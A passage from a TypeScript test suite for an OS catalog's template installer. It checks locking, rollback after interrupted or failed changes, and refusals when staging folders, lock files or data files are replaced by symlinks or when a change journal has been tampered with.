  const plan = (await api.get("/os/api/catalog/templates/focus-desk/plan")).data.plan;
  assertPlanPlain(plan);
  assert.deepEqual(plan.pieces.map((p: any) => [p.kind, p.id, p.status, p.note ?? null]), [
    ["skin", "midnight-slate", "install", null],
    ["layout", "standard", "already_on", null],
    ["addon", "hello", "unavailable", ADDONS_OFF],
    ["feature", "school", "enable", null],
    ["feature", "youtube", "enable", "Switched on because Music needs it."],
    ["feature", "music", "enable", null],
  ]);
  assert.equal(plan.runsCode, false, "nothing that runs code is left in it");

  // the running OS reads the switched-in files again and writes nothing more: a link left at the name a second save
  // of the switches would once have written through (data/features.json.<its process>.tmp) is never followed
  const outside = join(temp("bwos-outside-features-"), "mine.json");
  writeFileSync(outside, "{\"mine\":true}\n");
  const trap = join(data, `features.json.${srv.pid}.tmp`);
  symlinkSync(outside, trap);

  // no code consent needed: nothing in it runs code here
  const code = tree(repo);
  const ok = await api.post("/os/api/catalog/templates/install", { id: "focus-desk", confirmed: true, ...fx.pin("focus-desk") });
  assert.equal(ok.status, 200, JSON.stringify(ok.data));
  assert.equal(readFileSync(outside, "utf8"), "{\"mine\":true}\n", "nothing is written through the link");
  assert.ok(lstatSync(trap).isSymbolicLink(), "the link is left as it was");
  assert.ok(lstatSync(join(data, "features.json")).isFile(), "the switches are a plain file");
  rmSync(trap);
  assert.deepEqual(ok.data.installed, { skin: "Midnight Slate", addons: [], features: ["School", "YouTube Downloads", "Music"] });
  assert.deepEqual(ok.data.skipped, [{ kind: "addon", name: "Hello Starter", note: ADDONS_OFF }]);
  assert.deepEqual([ok.data.restarting, ok.data.skinActivated], [false, true]);
  assert.deepEqual(tree(repo), code, "no add-on is put in, and the OS's code isn't touched");
  assert.ok(!existsSync(listPath(repo)));
  assert.deepEqual(JSON.parse(readFileSync(join(data, "active-skin.json"), "utf8")), { id: "midnight-slate" });
  assert.deepEqual(JSON.parse(readFileSync(join(data, "features.json"), "utf8")), { school: true, music: true });
  const feats = (await api.get("/os/api/features")).data.features;
  assert.deepEqual([feats.school, feats.youtube, feats.music], [true, true, true]);
  // the look and switches went in as their own journaled change (no restart), and it's kept
  const txn = readTxn(data)!;
  assert.equal(txn.state, "committed");
  assert.deepEqual(txn.items.map((i) => [i.area, i.live]), [["data", "skins/midnight-slate"], ["data", "active-skin.json"], ["data", "features.json"]]);
  assert.equal(txn.addons, undefined, "no add-on folder is named in it");
  assert.deepEqual(leftovers(repo, data), []);
  assert.deepEqual(readdirSync(stageRoot(data)), [], "the staged copy is thrown away");
  assert.ok(!changePending(data));
  const view = (await api.get("/os/api/catalog")).data;
  assert.equal(view.activeSkin, "midnight-slate");
  assert.equal(view.addons.find((a: any) => a.id === "hello").installed, false);
  // the add-on is still skipped, so all that's left is the piece it can't have
  const left = view.templates.find((t: any) => t.id === "focus-desk").plan;
  assert.deepEqual([left.canInstall, left.installCount, left.unavailableCount], [false, 0, 1]);
});

test("a look added by hand is never replaced by a setup", async () => {
  const fx = fixture();
  const repo = fakeRepo();
  const box = await sandbox();
  configure(box, (c) => { c.updates = { managed: false }; });
  const mine = join(box.dir, "data", "skins", "midnight-slate");
  mkdirSync(mine, { recursive: true, mode: 0o700 });
  writeFileSync(join(mine, "skin.json"), skinJson("My Own Slate"));
  servers.push(await start(box, catalogEnv(await catalogServer(fx.files), repo), REPO, "server/start.ts"));
  const api = client(box);
  const before = tree(join(box.dir, "data", "skins"));
  const plan = (await api.get("/os/api/catalog/templates/focus-desk/plan")).data.plan;
  assert.deepEqual([plan.pieces[0].kind, plan.pieces[0].status, plan.pieces[0].note], ["skin", "unavailable", "A look with this name was added by hand on this OS, so the setup leaves it as it is."]);
  const r = await api.post("/os/api/catalog/templates/install", { id: "focus-desk", confirmed: true, ...fx.pin("focus-desk") });
  assert.equal(r.status, 200, JSON.stringify(r.data));
  assert.equal(r.data.installed.skin, null);
  assert.deepEqual(r.data.skipped.map((s: any) => s.kind), ["skin", "addon"]);
  assert.deepEqual(tree(join(box.dir, "data", "skins")), before, "the hand-made look is byte-identical");
  assert.ok(!existsSync(join(box.dir, "data", "active-skin.json")), "and isn't chosen");
});

// ---------------------------------------------------------------------------------------------------------------------
// The change's safety parts, through the server: the shared lock, a pending change, private staging, links

test("a setup never starts over an OS update, another change or one that's pending, and never stages or switches through a link", async () => {
  const fx = fixture();
  const repo = fakeRepo();
  const { box, api } = await osAt(repo, await catalogServer(fx.files), false);
  const data = join(box.dir, "data");
  const body = { id: "focus-desk", confirmed: true, ...fx.pin("focus-desk") };
  const code = tree(repo);
  const lookBefore = look(box);
  const unchanged = (why: string) => {
    assert.deepEqual(tree(repo), code, `${why}: the code is as it was`);
    assert.deepEqual(look(box), lookBefore, `${why}: the looks and switches are as they were`);
    const stages = stageRoot(data);
    assert.deepEqual(existsSync(stages) ? readdirSync(stages) : [], [], `${why}: nothing staged is left`);
  };
  const refusedWith = async (why: string, status: number, error: string) => {
    const r = await api.post("/os/api/catalog/templates/install", body);
    assert.deepEqual([r.status, r.data.error, r.data.plain], [status, error, true], why);
    assertPlain(r.data.error);
    unchanged(why);
  };
  const BUSY = "An OS update or another add-on change is running. Try again when it's finished.";

  // the one change lock, held by another process (here, this test's), however it's held: the server never takes it over
  const release = takeChangeLock(repo);
  assert.ok(release);
  await refusedWith("lock held", 409, BUSY);
  release!();
  // held by an OS update the way update.sh holds it (catalog-cli hold-lock), until the update lets go
  const reply = join(temp("bwos-hold-"), "reply");
  const holder = spawn(process.execPath, [CLI, "hold-lock", "--dir", repo, "--reply", reply], { stdio: ["pipe", "ignore", "ignore"] });
  for (let i = 0; i < 100 && !(existsSync(reply) && readFileSync(reply, "utf8").startsWith("held")); i++) await new Promise((r) => setTimeout(r, 100));
  assert.match(readFileSync(reply, "utf8"), /^held \d+/);
  await refusedWith("update holding the lock", 409, BUSY);
  holder.stdin!.end();
  await new Promise<void>((r) => holder.on("exit", () => r()));
  // the lock's file is a link to somewhere else: never followed, and the change doesn't start
  const lockOutside = join(temp("bwos-lock-outside-"), "lock");
  writeFileSync(lockOutside, "mine\n");
  rmSync(join(repo, ".bwos-change.lock"), { force: true });
  rmSync(join(repo, ".bwos-change.lock-journal"), { force: true });
  symlinkSync(lockOutside, join(repo, ".bwos-change.lock"));
  await refusedWith("lock file through a link", 409, BUSY);
  assert.equal(readFileSync(lockOutside, "utf8"), "mine\n", "nothing is written through the link");
  rmSync(join(repo, ".bwos-change.lock"));

  // a change that's pending, interrupted, or whose journal can't be read, is in a state this OS never writes, or names
  // a settled state but doesn't hold together: nothing new starts over it, and it's never written over
  ensurePrivateDir(data, "catalog-addons");
  for (const journal of [
    "not a journal", JSON.stringify({ version: 2, state: "prepared" }), JSON.stringify({ version: 2, state: "switched" }), JSON.stringify({ version: 2, state: "rolling_back" }),
    JSON.stringify({ version: 2, state: "kept" }), JSON.stringify({ version: 2, state: "committed" }), JSON.stringify({ version: 2, state: "rolled_back" }),
  ]) {
    writeFileSync(txnFile(data), journal);
    await refusedWith(`journal: ${journal}`, 409, "Your last add-on change is still being checked or put back. Try again in a minute.");
    assert.equal(readFileSync(txnFile(data), "utf8"), journal, "the journal is left for the next start to settle");
  }
  rmSync(txnFile(data));

  // the private staging folder is a link to somewhere else, or its parent is open to the group: refused before anything
  // is staged there
  const priv = join(data, "catalog-addons");
  const NOT_PRIVATE = "Focus Desk wasn't installed. The folder add-on checks are made in isn't private to this OS, so nothing was changed.";
  const kept = join(data, "catalog-addons-kept");
  renameSync(priv, kept);
  const elsewhere = temp("bwos-elsewhere-");
  symlinkSync(elsewhere, priv);
  await refusedWith("staging through a link", 409, NOT_PRIVATE);
  assert.deepEqual(readdirSync(elsewhere), [], "nothing is staged through the link");
  rmSync(priv);
  renameSync(kept, priv);
  chmodSync(priv, 0o770);
  await refusedWith("staging under a group-writable folder", 409, NOT_PRIVATE);
  chmodSync(priv, 0o700);

  // the looks folder is a link to somewhere else: the look isn't switched in there, nor are the switches beside it
  const skinsDir = join(data, "skins");
  const hadSkins = existsSync(skinsDir);
  if (hadSkins) renameSync(skinsDir, join(data, "skins-kept"));
  const outside = temp("bwos-outside-skins-");
  symlinkSync(outside, skinsDir);
  const r = await api.post("/os/api/catalog/templates/install", body);
  assert.deepEqual([r.status, r.data.error, r.data.plain], [409, "Focus Desk wasn't installed. A folder or file add-on changes go through is a link to somewhere else, so nothing was changed.", true]);
  assertPlain(r.data.error);
  assert.deepEqual(readdirSync(outside), [], "nothing is written through the link");
  assert.deepEqual([look(box).active, look(box).features], [lookBefore.active, lookBefore.features]);
  assert.deepEqual(tree(repo), code);
  assert.ok(!changePending(data), "the refused change isn't left pending");
  assert.deepEqual(readdirSync(stageRoot(data)), []);
  const told = (await api.get("/os/api/catalog")).data.lastAddonChange;
  assert.deepEqual([told.state, told.message], ["refused", r.data.error]);
  rmSync(skinsDir);
  if (hadSkins) renameSync(join(data, "skins-kept"), skinsDir);

  // a request the server can't read: one fixed sentence, not marked plain, so the screen shows its own words
  const garbled = await fetch(`${box.base}/os/api/catalog/templates/install`, { method: "POST", headers: { cookie: `bwos=${TOKEN}`, "content-type": "application/json" }, body: "{not json" });
  assert.equal(garbled.status, 400);
  assert.deepEqual(await garbled.json(), { error: OWNER_FALLBACK });
  unchanged("a request it can't read");

  // all clear: the same setup goes in, and lets go of the lock
  const ok = await api.post("/os/api/catalog/templates/install", body);
  assert.equal(ok.status, 200, JSON.stringify(ok.data));
  assert.equal(look(box).active?.includes("midnight-slate"), true);
  const again = takeChangeLock(repo);
  assert.ok(again, "the change lock is let go");
  again!();
  assert.deepEqual(leftovers(repo, data), []);
});

// ---------------------------------------------------------------------------------------------------------------------
// The switch with a template's look and switches in it, the guard after the restart, and the start-up put-back

/** What a switch leaves beside what it switched (none once it's settled): in the code's folders, its pending marker,
 *  and in the data folder and its looks folder. */
function leftovers(root: string, data: string): string[] {
  const swaps = (dir: string, label: string) => (existsSync(dir) ? readdirSync(dir).filter((n) => n.startsWith(".catalog-swap-")).map((n) => `${label}${n}`) : []);
  const r = realpathSync(root);
  const d = realpathSync(data);
  return [
    ...swaps(r, ""), ...swaps(join(r, "addons"), "addons/"), ...(existsSync(join(r, ".bwos-catalog-pending")) ? [".bwos-catalog-pending"] : []),
    ...swaps(d, "data/"), ...swaps(join(d, "skins"), "data/skins/"),
  ];
}

/** Run `fn` while this process holds the OS's change lock (as a server making a change, or update.sh, would). */
function holding<T>(root: string, fn: () => T): T {
  const release = takeChangeLock(root);
  assert.ok(release, "the change lock was free");
  try { return fn(); } finally { release!(); }
}

/** A live OS's code and data, a template's staged add-on, look and switches (staged in the data folder's private
 *  staging folder, the look and switches under .catalog-data), and the switch's items. `data` may be given (an OS's
 *  own data folder). */
function templateSwitch(data = temp("bwos-template-data-")) {
  const root = fakeRepo();
  mkdirSync(join(root, "dist"), { mode: 0o700 });
  writeFileSync(join(root, "dist", "index.html"), "old interface\n");
  mkdirSync(join(data, "skins", "old-look"), { recursive: true, mode: 0o700 });
  writeFileSync(join(data, "skins", "old-look", "skin.json"), skinJson("Old Look"));
  writeFileSync(join(data, "active-skin.json"), JSON.stringify({ id: "old-look" }));
  writeFileSync(join(data, "features.json"), JSON.stringify({ pages: true }));
  writeFileSync(join(data, "notes.json"), "{\"mine\":true}\n");

  const stage = makeStageDir(data, STAGE_REL, "install-focus-desk");
  copyCodeIntoStage(root, stage);
  putAddonInStage(stage, "hello", new Map(Object.entries({
    "addon.json": manifest("hello", "Hello Starter"),
    "addon.ts": "export default { id: 'hello' };\n",
    "client.ts": "export default { id: 'hello' };\n",
    "server.ts": "export default { id: 'hello', mount() {} };\n",
  }).map(([k, v]) => [k, Buffer.from(v, "utf8")])));
  wireStage(stage);
  writeAddonListFile(listPath(stage), { version: 1, addons: [listEntryFromStage(stage, "hello", { commit: COMMIT, sha256: "c".repeat(64), source: "test", installedAt: "2026-12-08T00:00:00Z" })] });
  mkdirSync(join(stage, "dist"), { mode: 0o700 });
  writeFileSync(join(stage, "dist", "index.html"), "new interface\n");
  const staged = (live: string) => join(stage, ".catalog-data", ...live.split("/"));
  mkdirSync(staged("skins/midnight-slate"), { recursive: true, mode: 0o700 });
  writeFileSync(join(staged("skins/midnight-slate"), "skin.json"), skinJson("Midnight Slate"));
  writeFileSync(staged("active-skin.json"), JSON.stringify({ id: "midnight-slate" }));
  writeFileSync(staged("features.json"), JSON.stringify({ pages: true, school: true }));

  type Item = { live: string; kind: "dir" | "file"; next: string | null; area?: "data" };
  const spec = (health = { url: "http://127.0.0.1:9/os/login" as string | null, unit: "testos" as string | null, deadlineMs: 10_000, settleMs: 1_000 }) => ({
    action: "install" as const,
    addon: { id: "focus-desk", name: "Focus Desk" },
    addons: ["hello"],
    root,
    stage,
    oldPid: GONE_PID,
    health,
    expect: { present: ["hello"], absent: [] as string[] },
    items: [
      { live: "addons/hello", kind: "dir", next: join(stage, "addons", "hello") },
      ...["defs.ts", "client.ts", "ui.ts", "server.ts", ".catalog.json"].map((f): Item => ({ live: `addons/${f}`, kind: "file", next: join(stage, "addons", f) })),
      { live: "dist", kind: "dir", next: join(stage, "dist") },
      { live: "skins/midnight-slate", kind: "dir", next: staged("skins/midnight-slate"), area: "data" },
      { live: "active-skin.json", kind: "file", next: staged("active-skin.json"), area: "data" },
      { live: "features.json", kind: "file", next: staged("features.json"), area: "data" },
    ] as Item[],
  });
  return { root, data, stage, staged, spec };
}

/** Guard stand-ins on a made-up clock (starting now): the probe answers `answer()`, restarts are counted. */
function fakeDeps(answer: () => number | null) {
  let clock = Date.now();
  const restarts: (string | null)[] = [];
  const deps: GuardDeps = {
    probe: async () => answer(),
    alive: (pid) => pid === process.pid,
    restart: async (unit) => { restarts.push(unit); return true; },
    sleep: async (ms) => { clock += ms; },
    now: () => clock,
  };
  return { deps, restarts };
}

/** A test hook for applyTxn: stop (as if the process died) right after a step. */
const stopAt = (item: number, phase: ItemPhase) => (i: number, p: ItemPhase) => {
  if (i === item && p === phase) throw new SimulatedStop();
};

test("a failed health check after the restart puts the template's add-on, look and switches back together, byte for byte", async () => {
  const { root, data, stage, spec } = templateSwitch();
  const code = tree(root);
  const mine = tree(data, ["catalog-addons"]);
  const txn = holding(root, () => applyTxn(data, root, prepareTxn(data, spec())));
  // the staged copy is bound to the change: exactly stage/<its id>, the staged folder it was made in renamed to it
  assert.equal(txn.stage, join(realpathSync(stageRoot(data)), txn.id));
  assert.ok(!existsSync(stage));
  // switched: the add-on, the new look (chosen) and the new switches are all live
  assert.ok(existsSync(join(root, "addons", "hello", "addon.json")));
  assert.equal(readFileSync(join(root, "dist", "index.html"), "utf8"), "new interface\n");
  assert.ok(existsSync(join(data, "skins", "midnight-slate", "skin.json")));
  assert.deepEqual(JSON.parse(readFileSync(join(data, "active-skin.json"), "utf8")), { id: "midnight-slate" });
  assert.deepEqual(JSON.parse(readFileSync(join(data, "features.json"), "utf8")), { pages: true, school: true });
  assert.ok(existsSync(join(data, "skins", "old-look", "skin.json")), "other looks aren't touched");
  // the journal names its own data folder, and every replaced piece is put aside right beside itself (no rename crosses
  // a disk), the data pieces in the data folder
  assert.equal(txn.dataRoot, realpathSync(data));
  txn.items.forEach((item, i) => {
    const base = item.area === "data" ? realpathSync(data) : txn.root;
    assert.equal(existsSync(join(dirname(join(base, item.live)), `.catalog-swap-${txn.id}-${i}-old`)), item.had, `${item.live} is put aside beside itself`);
  });
  assert.deepEqual(txn.items.filter((i) => i.area === "data").map((i) => [i.live, i.had]), [["skins/midnight-slate", false], ["active-skin.json", true], ["features.json", true]]);

  // the new server never comes up: everything is put back, the code and the data
  let restarted = false;
  const { deps, restarts } = fakeDeps(() => (restarted ? 200 : null));
  const realRestart = deps.restart;
  deps.restart = async (u) => { restarted = true; return realRestart(u); };
  assert.equal(await superviseTxn(data, root, deps, txn.id), "rolled_back");
  assert.deepEqual(tree(root), code, "the add-on, its wiring, the list and the interface are put back");
  assert.deepEqual(tree(data, ["catalog-addons"]), mine, "the looks, the chosen look and the switches are put back");
  assert.deepEqual(leftovers(root, data), [], "nothing is left beside what was switched");
  assert.ok(!existsSync(txn.stage!), "the staged copy goes with it");
  assert.deepEqual(restarts, ["testos"]);
  const last = readLast(data)!;
  assert.equal(last.state, "rolled_back");
  assert.equal(last.message, "Installing Focus Desk was undone because your OS didn't start cleanly in time afterwards. Everything was put back the way it was, and your OS is running its previous version.");
  assertPlain(last.message);
  assert.ok(!switchPending(data));
});

test("a template's switch stopped at any step, its look and switches too, is put back exactly by whoever holds the lock next", () => {
  // items: 0 the add-on, 1-5 the lists, 6 the interface, 7 the look, 8 the chosen look, 9 the switches
  const stops: [number, ItemPhase][] = [[0, "placing"], [6, "saving"], [7, "copying"], [7, "placing"], [8, "saving"], [8, "placing"], [9, "ready"], [9, "saving"], [9, "switched"]];
  for (const [item, phase] of stops) {
    const { root, data, spec } = templateSwitch();
    const code = tree(root);
    const mine = tree(data, ["catalog-addons"]);
    const txn = holding(root, () => prepareTxn(data, spec()));
    assert.throws(() => holding(root, () => applyTxn(data, root, txn, { after: stopAt(item, phase) })), SimulatedStop);
    assert.equal(readTxn(data)!.state, "prepared", `${item}/${phase}: still prepared`);
    assert.ok(changePending(data));
    assert.throws(() => prepareTxn(data, spec()), /still being checked or put back/, "no new change over it");
    // someone holds the change lock (its server, an update, a guard): left to them
    assert.equal(holding(root, () => recoverInterrupted(data, root)), "busy");
    assert.equal(readTxn(data)!.state, "prepared");
    // the lock free (its server is gone): put back, byte for byte, with nothing left beside it
    assert.equal(recoverInterrupted(data, root), "recovered", `${item}/${phase}`);
    assert.deepEqual(tree(root), code, `${item}/${phase}: the code is put back exactly`);
    assert.deepEqual(tree(data, ["catalog-addons"]), mine, `${item}/${phase}: the looks and switches are put back exactly`);
    assert.deepEqual(leftovers(root, data), [], `${item}/${phase}: nothing left beside it`);
    assert.deepEqual(readdirSync(stageRoot(data)), [], `${item}/${phase}: the staged copy goes`);
    assert.ok(!changePending(data));
    const last = readLast(data)!;
    assert.equal(last.message, "Installing Focus Desk was stopped part-way, so everything was put back the way it was.");
    assertPlain(last.message);
  }
});

test("the guard process puts a template's change back on its own, and the journal is never trusted for the OS's folders or a data piece's place", () => {
  const { root, data, spec } = templateSwitch();
  const code = tree(root);
  const mine = tree(data, ["catalog-addons"]);
  const txn = holding(root, () => applyTxn(data, root, prepareTxn(data, spec({ url: "http://127.0.0.1:9/os/login", unit: null, deadlineMs: 1_500, settleMs: 100 }))));
  assert.ok(switchPending(data));
  // a guard started for another OS's code refuses the journal and touches nothing
  const wrong = spawnSync(process.execPath, [CLI, "guard", "--data", data, "--root", fakeRepo(), "--txn", txn.id], { encoding: "utf8", timeout: 30_000 });
  assert.equal(wrong.stdout.trim(), "skipped");
  assert.ok(switchPending(data));
  const r = spawnSync(process.execPath, [CLI, "guard", "--data", data, "--root", root, "--txn", txn.id], { encoding: "utf8", timeout: 30_000 });
  assert.equal(r.status, 0, r.stderr);
  assert.equal(r.stdout.trim(), "rolled_back");
  assert.deepEqual(tree(root), code);
  assert.deepEqual(tree(data, ["catalog-addons"]), mine);
  assert.deepEqual(leftovers(root, data), []);
  assert.match(readLast(data)!.message, /^Installing Focus Desk was undone because your OS didn't start cleanly in time afterwards\. Everything was put back the way it was\./);

  // a data piece anywhere else (the change's own records, outside the data folder, another file, a reserved or
  // made-up look, a file inside a look, the looks folder itself) or an add-on folder the change doesn't name stops it
  // before it starts
  const b = templateSwitch();
  const code2 = tree(b.root);
  const mine2 = tree(b.data, ["catalog-addons"]);
  const bad: [string, "dir" | "file"][] = [
    ["catalog-addons/txn.json", "file"], ["catalog-addons", "dir"], ["../elsewhere.json", "file"], [".", "dir"], ["notes.json", "file"],
    ["skins/host", "dir"], ["skins/Old Look", "dir"], ["skins/midnight-slate/skin.json", "file"], ["features.json", "dir"], ["skins", "dir"],
  ];
  for (const [live, kind] of bad) {
    const s = b.spec();
    s.items = [...s.items.slice(0, 7), { live, kind, next: kind === "dir" ? b.staged("skins/midnight-slate") : b.staged("features.json"), area: "data" }];
    assert.throws(() => prepareTxn(b.data, s), /doesn't hold together/, live);
    assert.ok(!changePending(b.data), live);
  }
  const other = b.spec();
  other.items = [{ live: "addons/other", kind: "dir", next: join(b.stage, "addons", "hello") }, ...other.items.slice(1)];
  assert.throws(() => prepareTxn(b.data, other), /doesn't hold together/, "an add-on folder the change doesn't name");
  assert.deepEqual(tree(b.root), code2);
  assert.deepEqual(tree(b.data, ["catalog-addons"]), mine2);
  assert.equal(readTxn(b.data), null, "nothing was written down");

  // a written-down change whose journal was edited, or copied into another OS's data folder, is never acted on: the OS's
  // code folder and data folder are always the caller's own, never the journal's word for them
  const t = holding(b.root, () => prepareTxn(b.data, b.spec()));
  const real = readFileSync(txnFile(b.data), "utf8");
  const elsewhere = realpathSync(temp("bwos-elsewhere-"));
  for (const [what, edit] of [
    ["another data folder", (j: any) => { j.dataRoot = elsewhere; }],
    ["no data folder", (j: any) => { delete j.dataRoot; }],
    ["another code folder", (j: any) => { j.root = realpathSync(fakeRepo()); }],
    ["a staged copy that isn't its own", (j: any) => { j.stage = join(realpathSync(stageRoot(b.data)), "20261208000000-deadbeef"); }],
  ] as [string, (j: any) => void][]) {
    const j = JSON.parse(real);
    edit(j);
    writeFileSync(txnFile(b.data), JSON.stringify(j));
    assert.throws(() => recoverInterrupted(b.data, b.root), /doesn't hold together/, what);
  }
  writeFileSync(txnFile(b.data), real);
  const otherData = temp("bwos-other-data-");
  mkdirSync(join(otherData, "catalog-addons"), { recursive: true, mode: 0o700 });
  copyFileSync(txnFile(b.data), txnFile(otherData));
  assert.throws(() => recoverInterrupted(otherData, b.root), /doesn't hold together/, "a journal copied into another OS's data folder");
  assert.throws(() => recoverInterrupted(b.data, realpathSync(fakeRepo())), /doesn't hold together/, "another OS's code folder");
  assert.deepEqual(readdirSync(elsewhere), []);
  assert.deepEqual(tree(b.data, ["catalog-addons"]), mine2);
  // as written, by its own OS: put back
  assert.equal(t.dataRoot, realpathSync(b.data));
  assert.equal(recoverInterrupted(b.data, b.root), "recovered");
  assert.deepEqual(tree(b.root), code2);

  // the looks folder, or the switches file, is a link to somewhere else: refused before anything moves
  for (const linked of ["skins", "features.json"]) {
    const c = templateSwitch();
    const outside = temp("bwos-outside-");
    const target = linked === "skins" ? outside : join(outside, "features.json");
    if (linked === "features.json") writeFileSync(target, "{\"pages\":false}\n");
    rmSync(join(c.data, linked), { recursive: true, mode: 0o700 });
    symlinkSync(target, join(c.data, linked));
    const codeC = tree(c.root);
    const outsideBefore = tree(outside);
    assert.throws(() => prepareTxn(c.data, c.spec()), (e: unknown) => e instanceof PlainRefusal && /link to somewhere else/.test(e.message), linked);
    assert.deepEqual(tree(outside), outsideBefore, `${linked}: nothing is written through the link`);
    assert.deepEqual(tree(c.root), codeC, `${linked}: the code is as it was`);
    assert.ok(!changePending(c.data));
  }
});

test("a template's change stopped part-way, or of data alone and switched, is put back as the OS starts (server/start.ts), before it loads, and no setup installs when it isn't started that way", async () => {
  const fx = fixture();
  const catalogUrl = await catalogServer(fx.files);
  /** An OS whose data folder holds a template's change stopped right after its chosen look was switched in. */
  /** What a template touches in a running OS's data folder (the server keeps its own files there too). */
  const touched = (data: string) => ({
    skins: tree(join(data, "skins")),
    ...Object.fromEntries(["active-skin.json", "features.json", "notes.json"].map((f) => [f, readFileSync(join(data, f), "utf8")])),
  });
  const interrupted = async () => {
    const box = await sandbox();
    configure(box, (c) => { c.updates = { managed: false }; c.catalog = { allowAddonInstalls: true }; });
    const data = join(box.dir, "data");
    mkdirSync(data, { recursive: true, mode: 0o700 });
    const sw = templateSwitch(data);
    const code = tree(sw.root);
    const mine = touched(data);
    const txn = holding(sw.root, () => prepareTxn(data, sw.spec()));
    assert.throws(() => holding(sw.root, () => applyTxn(data, sw.root, txn, { after: stopAt(8, "placing") })), SimulatedStop);
    assert.ok(existsSync(join(sw.root, "addons", "hello")), "the add-on was switched in");
    assert.ok(existsSync(join(data, "skins", "midnight-slate")), "and the look");
    assert.deepEqual(JSON.parse(readFileSync(join(data, "active-skin.json"), "utf8")), { id: "midnight-slate" }, "and the chosen look");
    return { box, data, root: sw.root, code, mine };
  };

  // started the usual way: put back before the server loads anything, then the server starts on what was there
  const a = await interrupted();
  const srv = await start(a.box, catalogEnv(catalogUrl, a.root), REPO, "server/start.ts");
  servers.push(srv);
  assert.deepEqual(tree(a.root), a.code, "the code is put back exactly as the OS started");
  assert.deepEqual(touched(a.data), a.mine, "the looks, the chosen look and the switches too");
  assert.match(logOf(srv), /an add-on change that was stopped part-way was put back before the OS loaded/);
  assert.deepEqual(leftovers(a.root, a.data), [], "nothing left beside it, the lock let go");
  assert.equal(readTxn(a.data)!.state, "rolled_back");
  const view = (await client(a.box).get("/os/api/catalog")).data;
  assert.deepEqual([view.lastAddonChange.state, view.lastAddonChange.message], ["rolled_back", "Installing Focus Desk was stopped part-way, so everything was put back the way it was."]);
  assert.equal(view.canInstallAddons, true);
  assert.deepEqual(JSON.parse(readFileSync(join(a.data, "active-skin.json"), "utf8")), { id: "old-look" });

  // started without that step (node server/index.ts by hand): the same put-back runs first (server/boot-gate.ts, its
  // first import after the seal); a template's plan can still be looked at (its add-ons skipped and named), but no setup
  // installs, its look and switches alone neither, until it's started the usual way
  const b = await interrupted();
  const alone = await start(b.box, catalogEnv(catalogUrl, b.root));
  servers.push(alone);
  assert.match(logOf(alone), /an add-on change that was stopped part-way was put back before the OS loaded/);
  assert.deepEqual(tree(b.root), b.code);
  assert.deepEqual(touched(b.data), b.mine);
  const api = client(b.box);
  const view2 = (await api.get("/os/api/catalog")).data;
  assert.equal(view2.canInstallAddons, false);
  const NOT_BOOTED = "Your OS was started in a way that skips its add-on safety step, so add-ons can't be installed or removed until it's started the usual way. Skins can be installed and switched live here anytime.";
  assert.equal(view2.whyNoAddons, NOT_BOOTED);
  const plan = (await api.get("/os/api/catalog/templates/focus-desk/plan")).data.plan;
  assertPlanPlain(plan);
  assert.deepEqual(plan.pieces.find((p: any) => p.kind === "addon"), { ...plan.pieces.find((p: any) => p.kind === "addon"), status: "unavailable", note: NOT_BOOTED });
  const refused = await api.post("/os/api/catalog/templates/install", { id: "focus-desk", confirmed: true, ...fx.pin("focus-desk") });
  assert.deepEqual([refused.status, refused.data.error, refused.data.plain], [
    409, "Your OS was started in a way that skips its safety step for changes, so setups can't be installed until it's started the usual way. Nothing on your OS was changed.", true,
  ]);
  assertPlain(refused.data.error);
  assert.deepEqual(tree(b.root), b.code, "no add-on is put in");
  assert.deepEqual(touched(b.data), b.mine, "and the look and switches are as they were");

  // a template's change of data alone (its look and switches, no add-on: no restart, no guard), switched but never
  // taken up and kept by the server that made it (it died): put back as the OS starts, before the switches or looks
  // are read, so the running OS has exactly what's on disk
  const c = await sandbox();
  configure(c, (cfg) => { cfg.updates = { managed: false }; });
  const cData = join(c.dir, "data");
  mkdirSync(cData, { recursive: true, mode: 0o700 });
  const sw = templateSwitch(cData);
  const cCode = tree(sw.root);
  const cMine = touched(cData);
  const full = sw.spec({ url: null, unit: null, deadlineMs: 150_000, settleMs: 0 });
  const dataOnly = { ...full, addons: undefined, expect: { present: [], absent: [] }, items: full.items.filter((i) => i.area === "data") };
  const switched = holding(sw.root, () => applyTxn(cData, sw.root, prepareTxn(cData, dataOnly)));
  assert.equal(switched.state, "switched");
  assert.deepEqual(JSON.parse(readFileSync(join(cData, "features.json"), "utf8")), { pages: true, school: true }, "its switches were switched in");
  const cSrv = await start(c, catalogEnv(catalogUrl, sw.root), REPO, "server/start.ts");
  servers.push(cSrv);
  assert.match(logOf(cSrv), /an add-on change that was stopped part-way was put back before the OS loaded/);
  assert.deepEqual(touched(cData), cMine, "the looks, the chosen look and the switches are put back exactly");
  assert.deepEqual(tree(sw.root), cCode);
  assert.equal(readTxn(cData)!.state, "rolled_back");
  assert.deepEqual(leftovers(sw.root, cData), []);
  const cFeats = (await client(c).get("/os/api/features")).data.features;
  assert.deepEqual([cFeats.pages, cFeats.school], [true, false], "the running OS has the switches that were put back");
});

// ---------------------------------------------------------------------------------------------------------------------
// Who may install a setup, what it may switch on, and what it may reuse

test("an OS with sign-in off never looks over or installs a setup: no stand-in owner", async () => {
  const fx = fixture();
  const repo = fakeRepo();
  const box = await sandbox();
  configure(box, (c) => { c.updates = { managed: false }; c.catalog = { allowAddonInstalls: true }; });
  servers.push(await start(box, { ...catalogEnv(await catalogServer(fx.files), repo), BWOS_TOKEN: "", BWOS_USERS: "" }, REPO, "server/start.ts"));
  const code = tree(repo);
  const before = look(box);
  const NO_SIGN_IN = "Setups can only be looked over or installed on an OS with sign-in turned on, from the owner's own sign-in.";
  // every request there stands in for the owner, with or without a cookie: both routes refuse it
  for (const headers of [{} as Record<string, string>, { cookie: `bwos=${TOKEN}` }]) {
    const plan = await fetch(`${box.base}/os/api/catalog/templates/focus-desk/plan`, { headers });
    assert.equal(plan.status, 403);
    assert.deepEqual(await plan.json(), { error: NO_SIGN_IN, plain: true });
    const install = await fetch(`${box.base}/os/api/catalog/templates/install`, {
      method: "POST", headers: { ...headers, "content-type": "application/json" },
      body: JSON.stringify({ id: "focus-desk", confirmed: true, confirmedCodeExecution: true, ...fx.pin("focus-desk") }),
    });
    assert.equal(install.status, 403);
    assert.deepEqual(await install.json(), { error: NO_SIGN_IN, plain: true });
    // the catalog shows each template's card from the catalog alone: its pieces by name, no plan worked out here
    for (const [method, path] of [["GET", "/os/api/catalog"], ["POST", "/os/api/catalog/refresh"]]) {
      const view = await (await fetch(`${box.base}${path}`, { method, headers: { ...headers, ...(method === "POST" ? { "content-type": "application/json" } : {}) }, ...(method === "POST" ? { body: "{}" } : {}) })).json();
      const card = view.templates.find((t: any) => t.id === "focus-desk");
